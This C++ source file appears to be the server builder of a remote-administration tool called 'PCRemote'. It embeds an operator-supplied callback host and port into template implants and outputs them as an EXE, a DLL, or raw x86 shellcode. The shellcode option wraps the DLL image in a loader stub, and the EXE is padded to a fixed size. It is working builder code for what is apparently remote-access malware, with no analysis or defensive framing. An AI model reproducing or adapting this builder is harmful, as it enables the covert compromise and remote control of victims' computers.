#define WIN32_LEAN_AND_MEAN
#include <Windows.h>

#include "ServerBuilder.h"
#include "ServerShellcodeStub.h"
#include "../../shared/ServerConfig.h"

#include <cstring>
#include <cstdint>
#include <string>
#include <vector>

namespace
{
	// Keep the historical executable package size shown by Explorer as
	// 322 KB (328,972 bytes), as expected by existing deployments. The
	// embedded configuration remains the final structure in the file.
	constexpr ULONGLONG kLegacyServerExecutableBytes = 328972;
	constexpr ULONGLONG kLegacyServerImageBytes =
		kLegacyServerExecutableBytes -
		sizeof(pcremote_config::EmbeddedServerConfig);

	std::wstring JoinPath(const std::wstring& directory,
		const wchar_t* name)
	{
		if (directory.empty())
			return name != NULL ? name : L"";
		std::wstring path = directory;
		if (path.back() != L'\\' && path.back() != L'/')
			path += L'\\';
		if (name != NULL)
			path += name;
		return path;
	}

	std::wstring ErrorMessage(DWORD error)
	{
		wchar_t* message = NULL;
		const DWORD length = ::FormatMessageW(
			FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM |
			FORMAT_MESSAGE_IGNORE_INSERTS, NULL, error, 0,
			reinterpret_cast<LPWSTR>(&message), 0, NULL);
		std::wstring text = length > 0 && message != NULL
			? std::wstring(message, length)
			: L"Windows error " + std::to_wstring(error);
		if (message != NULL)
			::LocalFree(message);
		while (!text.empty() &&
			(text.back() == L'\r' || text.back() == L'\n'))
			text.pop_back();
		return text;
	}

	bool WideToUtf8(const std::wstring& text, std::string& result)
	{
		result.clear();
		if (text.empty())
			return false;
		const int length = ::WideCharToMultiByte(CP_UTF8,
			WC_ERR_INVALID_CHARS, text.data(), static_cast<int>(text.size()),
			NULL, 0, NULL, NULL);
		if (length <= 0)
			return false;
		result.resize(static_cast<size_t>(length));
		return ::WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS,
			text.data(), static_cast<int>(text.size()), &result[0],
			length, NULL, NULL) == length;
	}

	bool CopyRequiredFile(const std::wstring& source,
		const std::wstring& destination, std::wstring& errorText)
	{
		if (::CopyFileW(source.c_str(), destination.c_str(), FALSE))
			return true;
		errorText = L"复制文件失败：" + source + L"\r\n" +
			ErrorMessage(::GetLastError());
		return false;
	}

	bool ReadRequiredFile(const std::wstring& source,
		std::vector<unsigned char>& data, std::wstring& errorText)
	{
		data.clear();
		HANDLE file = ::CreateFileW(source.c_str(), GENERIC_READ,
			FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL,
			NULL);
		if (file == INVALID_HANDLE_VALUE)
		{
			errorText = L"读取文件失败：" + source + L"\r\n" +
				ErrorMessage(::GetLastError());
			return false;
		}
		LARGE_INTEGER fileSize = {};
		if (!::GetFileSizeEx(file, &fileSize) || fileSize.QuadPart < 0 ||
			fileSize.QuadPart > 128 * 1024 * 1024)
		{
			errorText = L"文件大小无效：" + source;
			::CloseHandle(file);
			return false;
		}
		data.resize(static_cast<size_t>(fileSize.QuadPart));
		DWORD read = 0;
		const BOOL readResult = data.empty() ||
			::ReadFile(file, data.data(), static_cast<DWORD>(data.size()),
				&read, NULL);
		const DWORD readError = readResult ? ERROR_SUCCESS :
			::GetLastError();
		::CloseHandle(file);
		if (!readResult || read != data.size())
		{
			errorText = L"读取文件内容失败：" + source + L"\r\n" +
				ErrorMessage(readError != ERROR_SUCCESS ? readError :
					ERROR_READ_FAULT);
			return false;
		}
		return true;
	}

	bool WriteRequiredFile(const std::wstring& destination,
		const std::vector<unsigned char>& data, std::wstring& errorText)
	{
		HANDLE file = ::CreateFileW(destination.c_str(), GENERIC_WRITE,
			0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
		if (file == INVALID_HANDLE_VALUE)
		{
			errorText = L"创建输出文件失败：" + destination + L"\r\n" +
				ErrorMessage(::GetLastError());
			return false;
		}
		DWORD written = 0;
		const BOOL writeResult = data.empty() ||
			::WriteFile(file, data.data(), static_cast<DWORD>(data.size()),
				&written, NULL);
		const DWORD writeError = writeResult ? ERROR_SUCCESS :
			::GetLastError();
		::FlushFileBuffers(file);
		::CloseHandle(file);
		if (!writeResult || written != data.size())
		{
			errorText = L"写入输出文件失败：" + destination + L"\r\n" +
				ErrorMessage(writeError != ERROR_SUCCESS ? writeError :
					ERROR_WRITE_FAULT);
			return false;
		}
		return true;
	}

	bool DeleteOptionalFile(const std::wstring& path,
		std::wstring& errorText)
	{
		if (::DeleteFileW(path.c_str()))
			return true;
		const DWORD error = ::GetLastError();
		if (error == ERROR_FILE_NOT_FOUND || error == ERROR_PATH_NOT_FOUND)
			return true;
		errorText = L"无法清理旧的服务端依赖：" + path + L"\r\n" +
			ErrorMessage(error);
		return false;
	}

	bool IsSupportedOutputType(pcremote::ServerOutputType outputType)
	{
		return outputType == pcremote::ServerOutputType::Executable ||
			outputType == pcremote::ServerOutputType::DynamicLibrary ||
			outputType == pcremote::ServerOutputType::ShellcodeBinary;
	}

	const wchar_t* TemplateNameForOutputType(
		pcremote::ServerOutputType outputType)
	{
		return outputType == pcremote::ServerOutputType::Executable ?
			L"MainDllHost.exe" : L"PCRemoteServer.dll";
	}

	const wchar_t* TargetNameForOutputType(
		pcremote::ServerOutputType outputType)
	{
		switch (outputType)
		{
		case pcremote::ServerOutputType::Executable:
			return L"server.exe";
		case pcremote::ServerOutputType::DynamicLibrary:
			return L"server.dll";
		case pcremote::ServerOutputType::ShellcodeBinary:
			return L"server.bin";
		default:
			return L"server.out";
		}
	}

	void AppendEmbeddedConfig(std::vector<unsigned char>& data,
		const pcremote_config::EmbeddedServerConfig& config)
	{
		const unsigned char* bytes =
			reinterpret_cast<const unsigned char*>(&config);
		data.insert(data.end(), bytes, bytes + sizeof(config));
	}

	bool VerifyEmbeddedConfigBytes(
		const std::vector<unsigned char>& data,
		const pcremote_config::EmbeddedServerConfig& expected,
		std::wstring& errorText)
	{
		if (data.size() < sizeof(expected))
		{
			errorText = L"生成后配置验证失败：输出数据过短。";
			return false;
		}
		pcremote_config::EmbeddedServerConfig actual = {};
		std::memcpy(&actual, data.data() + data.size() - sizeof(actual),
			sizeof(actual));
		if (pcremote_config::IsValid(actual) &&
			std::memcmp(&actual, &expected, sizeof(actual)) == 0)
			return true;
		errorText = L"生成后配置验证失败，请勿加载该服务端文件。";
		return false;
	}

	bool BuildShellcodeImage(const std::vector<unsigned char>& dllImage,
		std::vector<unsigned char>& shellcode, std::wstring& errorText)
	{
		if (dllImage.size() > 128 * 1024 * 1024)
		{
			errorText = L"DLL 模板过大，无法封装为 shellcode。";
			return false;
		}
		shellcode.assign(pcremote::kServerShellcodeX86Stub,
			pcremote::kServerShellcodeX86Stub +
				sizeof(pcremote::kServerShellcodeX86Stub));
		const unsigned char marker[] = {
			static_cast<unsigned char>(
				pcremote::kServerShellcodePayloadSizeMarker),
			static_cast<unsigned char>(
				pcremote::kServerShellcodePayloadSizeMarker >> 8),
			static_cast<unsigned char>(
				pcremote::kServerShellcodePayloadSizeMarker >> 16),
			static_cast<unsigned char>(
				pcremote::kServerShellcodePayloadSizeMarker >> 24)
		};
		size_t markerOffset = static_cast<size_t>(-1);
		for (size_t index = 0; index + sizeof(marker) <= shellcode.size();
			++index)
		{
			if (std::memcmp(shellcode.data() + index, marker,
				sizeof(marker)) == 0)
			{
				markerOffset = index;
				break;
			}
		}
		if (markerOffset == static_cast<size_t>(-1))
		{
			errorText = L"shellcode 模板缺少载荷大小标记。";
			return false;
		}
		const std::uint32_t payloadSize =
			static_cast<std::uint32_t>(dllImage.size());
		shellcode[markerOffset + 0] =
			static_cast<unsigned char>(payloadSize);
		shellcode[markerOffset + 1] =
			static_cast<unsigned char>(payloadSize >> 8);
		shellcode[markerOffset + 2] =
			static_cast<unsigned char>(payloadSize >> 16);
		shellcode[markerOffset + 3] =
			static_cast<unsigned char>(payloadSize >> 24);
		shellcode.insert(shellcode.end(), dllImage.begin(), dllImage.end());
		if (shellcode.size() >= 2 && shellcode[0] == 'M' &&
			shellcode[1] == 'Z')
		{
			errorText = L"shellcode 输出异常：文件头不应为 MZ。";
			return false;
		}
		return true;
	}

	bool VerifyEmbeddedConfig(const std::wstring& artifactPath,
		const pcremote_config::EmbeddedServerConfig& expected,
		std::wstring& errorText)
	{
		HANDLE executable = ::CreateFileW(artifactPath.c_str(),
			GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING,
			FILE_ATTRIBUTE_NORMAL, NULL);
		if (executable == INVALID_HANDLE_VALUE)
		{
			errorText = L"无法验证生成的服务端文件：\r\n" +
				ErrorMessage(::GetLastError());
			return false;
		}

		LARGE_INTEGER size = {};
		LARGE_INTEGER offset = {};
		pcremote_config::EmbeddedServerConfig actual = {};
		DWORD read = 0;
		bool valid = false;
		if (::GetFileSizeEx(executable, &size) &&
			size.QuadPart >= static_cast<LONGLONG>(sizeof(actual)))
		{
			offset.QuadPart = size.QuadPart - sizeof(actual);
			valid = ::SetFilePointerEx(executable, offset, NULL,
				FILE_BEGIN) &&
				::ReadFile(executable, &actual, sizeof(actual), &read,
					NULL) &&
				read == sizeof(actual) &&
				pcremote_config::IsValid(actual) &&
				std::memcmp(&actual, &expected, sizeof(actual)) == 0;
		}
		const DWORD verifyError = valid ? ERROR_SUCCESS :
			::GetLastError();
		::CloseHandle(executable);
		if (valid)
			return true;

		errorText = L"生成后配置验证失败，请勿加载该服务端文件。";
		if (verifyError != ERROR_SUCCESS)
			errorText += L"\r\n" + ErrorMessage(verifyError);
		return false;
	}
}

namespace pcremote
{
	bool BuildConfiguredServer(const std::wstring& templateDirectory,
		const std::wstring& outputDirectory,
		const std::wstring& host,
		unsigned short port,
		ServerOutputType outputType,
		std::wstring& outputArtifact,
		std::wstring& errorText)
	{
		outputArtifact.clear();
		errorText.clear();
		if (!IsSupportedOutputType(outputType))
		{
			errorText = L"不支持的服务端生成类型。";
			return false;
		}
		std::string utf8Host;
		if (port == 0 || !WideToUtf8(host, utf8Host) ||
			utf8Host.size() >= pcremote_config::kHostCapacity)
		{
			errorText = L"IP/主机名为空、过长或编码无效。";
			return false;
		}

		if (!::CreateDirectoryW(outputDirectory.c_str(), NULL))
		{
			const DWORD error = ::GetLastError();
			if (error != ERROR_ALREADY_EXISTS)
			{
				errorText = L"无法创建输出目录：\r\n" +
					ErrorMessage(error);
				return false;
			}
		}

		const wchar_t* sourceName = TemplateNameForOutputType(outputType);
		const wchar_t* targetName = TargetNameForOutputType(outputType);
		const std::wstring sourceHost = JoinPath(templateDirectory, sourceName);

		if (::GetFileAttributesW(sourceHost.c_str()) ==
				INVALID_FILE_ATTRIBUTES)
		{
			errorText = L"模板目录缺少服务端模板 " +
				std::wstring(sourceName) + L"：\r\n" +
				templateDirectory;
			return false;
		}

		const std::wstring targetHost = JoinPath(outputDirectory, targetName);
		pcremote_config::EmbeddedServerConfig config = {};
		config.magic = pcremote_config::kMagic;
		config.version = pcremote_config::kVersion;
		config.port = port;
		::CopyMemory(config.host, utf8Host.data(), utf8Host.size());
		config.checksum = pcremote_config::CalculateChecksum(config);

		if (outputType == ServerOutputType::ShellcodeBinary)
		{
			std::vector<unsigned char> dllImage;
			if (!ReadRequiredFile(sourceHost, dllImage, errorText))
				return false;
			if (dllImage.size() < 2 || dllImage[0] != 'M' ||
				dllImage[1] != 'Z')
			{
				errorText = L"shellcode 模板不是有效 DLL/PE 文件：" +
					sourceHost;
				return false;
			}
			AppendEmbeddedConfig(dllImage, config);
			if (!VerifyEmbeddedConfigBytes(dllImage, config, errorText))
				return false;
			std::vector<unsigned char> shellcode;
			if (!BuildShellcodeImage(dllImage, shellcode, errorText))
				return false;
			if (!WriteRequiredFile(targetHost, shellcode, errorText))
				return false;
		}
		else
		{
			if (!CopyRequiredFile(sourceHost, targetHost, errorText))
				return false;

			HANDLE executable = ::CreateFileW(targetHost.c_str(),
				FILE_APPEND_DATA, FILE_SHARE_READ, NULL, OPEN_EXISTING,
				FILE_ATTRIBUTE_NORMAL, NULL);
			if (executable == INVALID_HANDLE_VALUE)
			{
				errorText = L"无法写入生成的服务端文件：\r\n" +
					ErrorMessage(::GetLastError());
				return false;
			}
			LARGE_INTEGER imageSize = {};
			if (!::GetFileSizeEx(executable, &imageSize) ||
				imageSize.QuadPart < 0 ||
				static_cast<ULONGLONG>(imageSize.QuadPart) >
				kLegacyServerImageBytes)
			{
				const DWORD sizeError = ::GetLastError();
				::CloseHandle(executable);
				errorText = L"322 KB 服务端模板体积超限。";
				if (sizeError != ERROR_SUCCESS)
					errorText += L"\r\n" + ErrorMessage(sizeError);
				return false;
			}
			const size_t paddingLength = static_cast<size_t>(
				kLegacyServerImageBytes -
				static_cast<ULONGLONG>(imageSize.QuadPart));
			if (paddingLength != 0)
			{
				const std::vector<unsigned char> padding(paddingLength, 0);
				DWORD paddingWritten = 0;
				if (!::WriteFile(executable, padding.data(),
					static_cast<DWORD>(padding.size()), &paddingWritten, NULL) ||
					paddingWritten != padding.size())
				{
					const DWORD paddingError = ::GetLastError();
					::CloseHandle(executable);
					errorText = L"固定服务端为 322 KB 失败：\r\n" +
						ErrorMessage(paddingError != ERROR_SUCCESS ?
							paddingError : ERROR_WRITE_FAULT);
					return false;
				}
			}
			DWORD written = 0;
			const BOOL writeResult = ::WriteFile(executable, &config,
				sizeof(config), &written, NULL);
			const DWORD writeError = writeResult ? ERROR_SUCCESS :
				::GetLastError();
			::FlushFileBuffers(executable);
			::CloseHandle(executable);
			if (!writeResult || written != sizeof(config))
			{
				errorText = L"写入服务端配置失败：\r\n" +
					ErrorMessage(writeError != ERROR_SUCCESS
						? writeError : ERROR_WRITE_FAULT);
				return false;
			}
			if (!VerifyEmbeddedConfig(targetHost, config, errorText))
				return false;
		}

		const wchar_t* generatedTargets[] = {
			L"server.exe", L"server.dll", L"server.bin"
		};
		for (const wchar_t* generatedTarget : generatedTargets)
		{
			if (::lstrcmpW(generatedTarget, targetName) == 0)
				continue;
			if (!DeleteOptionalFile(JoinPath(outputDirectory,
				generatedTarget), errorText))
				return false;
		}

		const wchar_t* sidecars[] = {
			L"MainDll.dll", L"HPSocket_U.dll", L"HPSocket_UD.dll"
		};
		for (const wchar_t* sidecar : sidecars)
		{
			if (!DeleteOptionalFile(JoinPath(outputDirectory, sidecar),
				errorText))
				return false;
		}

		outputArtifact = targetHost;
		return true;
	}
}
